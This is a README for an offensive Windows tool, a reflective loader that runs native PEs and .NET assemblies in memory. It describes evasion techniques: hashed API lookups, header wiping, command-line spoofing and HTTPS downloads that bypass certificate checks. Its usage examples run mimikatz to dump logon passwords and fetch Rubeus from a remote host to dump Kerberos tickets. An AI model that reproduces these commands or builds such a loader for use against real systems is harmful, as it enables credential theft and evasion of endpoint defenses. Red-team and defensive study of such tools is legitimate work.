# Reflective PE Loader

A position-independent reflective loader for Windows that manually maps native PEs (DLLs and EXEs) into memory without using the Windows loader, and executes .NET assemblies in-memory via CLR hosting. Supports loading from both local files and remote HTTP/HTTPS URLs.

## Features

### Native PE Loading

Performs a full manual mapping of native x86 and x64 PE files by reimplementing the Windows loader from scratch:

- **PEB Walking** — Resolves core API functions (`VirtualAlloc`, `LoadLibraryA`, `GetProcAddress`, `VirtualProtect`, `NtFlushInstructionCache`, `RtlAddFunctionTable`) by traversing the Process Environment Block's `InMemoryOrderModuleList`. All module and function lookups use ROR13 hashing to avoid plaintext API strings in the binary.
- **PE Parsing** — Validates DOS/PE signatures, architecture (x86/x64), and file type (DLL vs EXE). Extracts section headers, data directories, image size, entry point, and preferred base address. Detects .NET assemblies early via the COM descriptor directory and routes them to the CLR loader.
- **Section Mapping** — Copies PE headers and each section to its correct virtual address offset within a freshly allocated memory region. Handles sections with no raw data (e.g. `.bss`) by relying on `VirtualAlloc`'s zero-initialization.
- **Base Relocations** — Calculates the delta between the preferred and actual base address, then walks the `.reloc` directory applying fixups for `IMAGE_REL_BASED_HIGHLOW` (x86), `IMAGE_REL_BASED_DIR64` (x64), `IMAGE_REL_BASED_HIGH`, and `IMAGE_REL_BASED_LOW` types.
- **Import Resolution** — Iterates the import directory, loads each dependency via `LoadLibraryA`, and resolves every imported function by name or ordinal. Writes resolved addresses into the Import Address Table (IAT). Falls back to `FirstThunk` when `OriginalFirstThunk` is zero.
- **Delay Import Resolution** — Eagerly resolves delay-loaded imports using the same mechanism, including caching module handles in the delay-load module handle table. Avoids reliance on the runtime delay-load helper.
- **TLS Callbacks** — Invokes Thread Local Storage callbacks with `DLL_PROCESS_ATTACH` in the correct order before calling the entry point, matching the behavior of the Windows loader.
- **Exception Handler Registration** — On x64, registers the `.pdata` function table via `RtlAddFunctionTable` so that structured exception handling works correctly in the loaded image. Skipped on x86 where SEH is stack-based.
- **Section Memory Protections** — Applies per-section page protections derived from the section characteristics flags (`EXECUTE`, `READ`, `WRITE`, `NOCACHE`). Memory starts as `PAGE_READWRITE` during mapping and is locked down after all modifications are complete.
- **Instruction Cache Flush** — Calls `NtFlushInstructionCache` to ensure the CPU executes the newly written code rather than stale cached data.
- **Entry Point Invocation** — Calls `DllMain(hModule, DLL_PROCESS_ATTACH, NULL)` for DLLs or the parameterless entry point for EXEs.
- **Export Resolution** — Walks the loaded image's export directory to find and call exported functions by name after loading. Handles forwarded exports by parsing the forward string, loading the target DLL, and resolving the function there.
- **Post-Load Cleanup** — Optionally zeros PE headers to remove `MZ`/`PE` signatures from memory, wipes the original raw bytes, and clears discardable sections like `.reloc`.

### .NET Assembly Execution

Detects .NET assemblies via the `IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR` and executes them in-memory by hosting the CLR:

- Initializes the CLR v4.0.30319 runtime via `ICLRMetaHost` and `ICorRuntimeHost`.
- Loads the assembly from a raw byte array into the default `AppDomain` using manually defined COM interfaces (`IAppDomain`, `IAssembly`, `IMethodInfo`) — no `#import` or type library dependency.
- Invokes the assembly's `Main` entry point with a properly constructed `string[]` argument array.
- Supports passing command-line arguments through to the .NET entry point.

### File and Network Loading

- **Local File Loading** — Reads any PE from disk into memory using `std::ifstream`.
- **HTTP/HTTPS Download** — Fetches PEs from remote URLs using WinHTTP. Supports automatic decompression, HTTPS with optional certificate validation bypass, content-length pre-allocation, and MZ header validation of downloaded content.

### Command-Line Argument Handling

- **Argument Passthrough** — The `-args` flag forwards arguments to the loaded program. For .NET assemblies, arguments are passed as `string[]` to `Main`. For native PEs, the PEB's command line is patched.
- **Command-Line Spoofing** — Overwrites the PEB `ProcessParameters->CommandLine`, the cached `GetCommandLineW()` buffer, and the cached `GetCommandLineA()` buffer. Prepends a fake `argv[0]` program name so `CommandLineToArgvW` parses arguments correctly.

## Usage

```
Loader.exe <path_or_url> [-args "arg1" "arg2" ...]
```

### Examples

Load a native DLL from disk:
```
Loader.exe C:\payload.dll
```

Load and execute a native EXE:
```
Loader.exe C:\mimikatz.exe -args "privilege::debug" "sekurlsa::logonpasswords" "exit"
```

Load a .NET assembly from disk with arguments:
```
Loader.exe C:\Rubeus.exe -args triage
```

Load a .NET assembly from a remote URL:
```
Loader.exe https://192.168.1.10:8443/Rubeus.exe -args dump /nowrap
```

## Architecture

```
main.cpp          — Entry point, argument parsing, file/URL routing
loader.h          — Class definition, hash constants, function typedefs
loader.cpp        — All loader logic (PEB walk, PE mapping, CLR hosting, HTTP)
pe_header.h/cpp   — PE header parsing and validation
peb.h             — Manual PEB/Ldr/ProcessParameters structure definitions
net_interfaces.h  — Manually defined COM interfaces for _AppDomain, _Assembly, _MethodInfo
```

## Build

Open in Visual Studio and build for x64 Debug or Release. Requires:

- Windows SDK (for `metahost.h`, `mscoree.h`, `winhttp.h`)
- .NET Framework 4.x targeting pack (for CLR hosting)
- MSVC C++ compiler with SEH support

Linked libraries: `mscoree.lib`, `winhttp.lib`.

## Limitations

- Native EXE loading is best-effort. EXEs that depend on being the primary process image, require CRT initialization, or access their own resources may not work correctly when reflectively loaded.
- .NET assemblies must target .NET Framework 4.x. .NET Core / .NET 5+ assemblies are not supported.
- The loader process must match the target PE's architecture (x64 loader for x64 PEs, x86 for x86).
- Command-line spoofing overwrites fixed-size buffers. Arguments longer than the original command line may be truncated.
